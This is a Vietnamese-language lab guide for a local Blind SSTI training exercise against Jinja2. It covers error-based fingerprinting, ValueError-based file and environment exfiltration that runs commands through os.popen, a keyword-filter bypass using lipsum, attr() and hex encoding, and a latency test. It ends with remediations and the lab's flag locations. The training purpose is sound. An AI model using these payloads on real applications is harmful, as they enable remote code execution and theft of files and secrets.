## Ethical Use (Read First)

- Run this lab only on localhost or in a private Docker network.
- Do not expose any service from this lab to the public Internet.
- Do not test these techniques on external systems without explicit written authorization.
- Treat all flags/secrets as training data and focus on remediation after reproduction.

---

# Lab Guide 01: Successful Errors (Blind SSTI)

Trong lab này, bạn sẽ đối mặt với một môi trường **Blind SSTI** thực thụ. Máy chủ sẽ không bao giờ trả về kết quả render (luôn rỗng), buộc bạn phải sử dụng lỗi hệ thống làm "kênh truyền tin" để trích xuất dữ liệu.

---

## Phase 1: Fingerprinting (Nhận diện mục tiêu)

Mục tiêu là xác định Template Engine mà không cần nhìn thấy kết quả tính toán (`echo`).

### 1. Kỹ thuật Error Signature
Gửi một payload sai cú pháp để ép server "la lên".
* **Payload:** `/render?content={{`
* **Cơ chế:** Khi Jinja2 gặp dấu mở ngoặc mà không có đóng ngoặc, nó sẽ ném ra `TemplateSyntaxError`. Vì mã nguồn sử dụng `str(e)`, bạn sẽ thấy tên engine xuất hiện trong thông báo lỗi 500.

### 2. Phân loại bằng Polyglot (Toán tử đặc trưng)
Sử dụng các toán tử logic để phân biệt Jinja2 (Python) với Twig (PHP).

* **Payload 1:** `{{ 7*'7' }}` 
    * **Kết quả:** HTTP 200 (Thành công ngầm).
    * **Tại sao:** Trong Python, chuỗi nhân số là hợp lệ (`'7777777'`). 
* **Payload 2:** `{{ 7/'0' }}`
* **Kết quả:** HTTP 500 (Lỗi thực thi).
* **Tại sao:** Phép chia cho chuỗi gây ra `TypeError` ở tầng Python, xác nhận Backend là Python/Jinja2 chứ không phải PHP/Twig.



---

## Phase 2: Data Exfiltration via ValueError

Khi đã biết là Jinja2, chúng ta sử dụng kỹ thuật **Successful Errors** để đọc file. Chúng ta không cần server render thành công, chúng ta cần nó **lỗi đúng cách**.

### 1. Liệt kê thư mục (Reconnaissance)
* **Payload:** `{{ [].index(config.__class__.__init__.__globals__['os'].listdir('.')) }}`
* **Tại sao hoạt động?** 

    1. `listdir('.')` trả về một mảng các file/folder.
    2. Hàm `.index()` của Python sẽ tìm kiếm mảng đó trong một danh sách rỗng `[]`.
    3. Chắc chắn không tìm thấy, Python ném lỗi: `ValueError: <Mảng_Dữ_Liệu> is not in list`.
    4. Toàn bộ danh sách file được "ép" vào chuỗi thông báo lỗi và hiện lên màn hình.

### 2. Đọc nội dung Flag
* **Payload:** `{{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /flag_rce.txt').read()) }}`
* **Cơ chế:** Tương tự như trên, hàm `read()` lấy nội dung flag. Khi `.index()` thất bại, nội dung flag bị rò rỉ ngay trong thông báo lỗi trả về cho người dùng.



---

## Phase 3: Advanced Bypass (Vượt rào Filter)

Tại `/safe-render`, các từ khóa như `_`, `os`, `globals` bị chặn. Chúng ta cần kỹ thuật **Obfuscation**.

### 1. Truy cập gián tiếp qua `lipsum`
Hàm `lipsum` có sẵn trong Jinja2 cho phép ta leo thang lên `__globals__` mà không cần dùng đối tượng `config` (thường bị soi kỹ).

### 2. Hex Encoding & `attr()`
Thay vì dùng dấu chấm (`.`) và chuỗi tường minh, ta dùng filter `attr` và mã Hex để lách qua bộ quét chuỗi (Scanner).
* `\x5f\x5fgl\x6fbals\x5f\x5f` = `__globals__`
* `\x6fs` = `os`

### 3. Parameter Pollution (Kỹ thuật Proxy)
Đưa tên biến nhạy cảm vào một tham số URL khác (`&key=...`) để payload chính không chứa từ khóa bị cấm.

* **Payload Bypass hoàn chỉnh:**
    ```text
    {{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}&key=FLAG_TASK4
    ```
* **Giải thích:**
    * `lipsum|attr(...)`: Truy cập `__globals__` bằng mã Hex.
    * `request.args.key`: Đọc chuỗi `FLAG_TASK4` từ URL. Vì filter chỉ quét tham số `content`, chuỗi này sẽ "vượt biên" an toàn.



---

## Bonus: Latency-based Blind SSTI
Nếu server không trả về bất kỳ lỗi nào (chỉ trả về 500 trắng), bạn phải dùng **Thời gian** làm thước đo.

* **Payload:** `{{ range(100000000)|list }}`
* **Dấu hiệu:** Nếu server mất vài giây mới phản hồi 500 thay vì phản hồi ngay lập tức, nghĩa là mã của bạn đã được thực thi (đang bận tạo mảng lớn trong RAM).

---

## Remediations (Cách sửa lỗi)
1.  **Dùng `render_template`:** Luôn truyền dữ liệu vào template tĩnh thay vì dùng `render_template_string`.
2.  **Generic Errors:** Không bao giờ dùng `str(e)` trong phản hồi HTTP. Chỉ log lỗi vào file nội bộ.
3.  **Sandboxing:** Sử dụng `Jinja2.sandbox.SandboxedEnvironment` để giới hạn các hàm nguy hiểm như `os`.


---

# Vị trí flag: 
* `./secret/flag_task2.txt` trong thư mục app đâng chạy
* `/flag_rce.txt` nằm ở root (`/`) 
* `flag_task4` là biến môi trường của os